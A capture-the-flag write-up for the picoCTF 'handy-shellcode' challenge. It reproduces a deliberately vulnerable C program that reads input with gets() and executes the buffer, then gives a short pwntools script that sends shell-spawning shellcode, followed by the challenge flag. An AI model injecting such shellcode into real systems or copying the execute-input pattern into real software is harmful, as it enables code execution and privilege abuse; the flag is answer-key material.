# Handy-shellcode solutions:
## Question:
This program executes any shellcode that you give it. Can you spawn a shell and use that to read the flag.txt? You can find the program in /problems/handy-shellcode_3_1a2e95a810eefe4a5994631812c0b8af on the shell server. Source.
## Hints:
You might be able to find some good shellcode online.
### source code: 
```
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>

#define BUFSIZE 148
#define FLAGSIZE 128

void vuln(char *buf){
  gets(buf);
  puts(buf);
}

int main(int argc, char **argv){

  setvbuf(stdout, NULL, _IONBF, 0);
  
  // Set the gid to the effective gid
  // this prevents /bin/sh from dropping the privileges
  gid_t gid = getegid();
  setresgid(gid, gid, gid);

  char buf[BUFSIZE];

  puts("Enter your shellcode:");
  vuln(buf);

  puts("Thanks! Executing now...");
  
  ((void (*)())buf)();


  puts("Finishing Executing Shellcode. Exiting now...");
  
  return 0;
}
```
# Understand code:
In main function: 
Main function declare an buf array with len BUFSIZE = 148
Then in vuln( ) , gets(buf) then puts(buf) . And finally, they call buf( ) .
# Solution:
We can input to buf a shellcode, then when the function call buf, it will spawn a shell for us to cat flag. 
# Code: 
```from pwn import *
s = process('./vuln')
shellcode = asm(shellcraft.i386.linux.sh())
s.sendline(shellcode)
s.interactive()
```
# Flag:
picoCTF{h4ndY_d4ndY_sh311c0d3_5843b402}
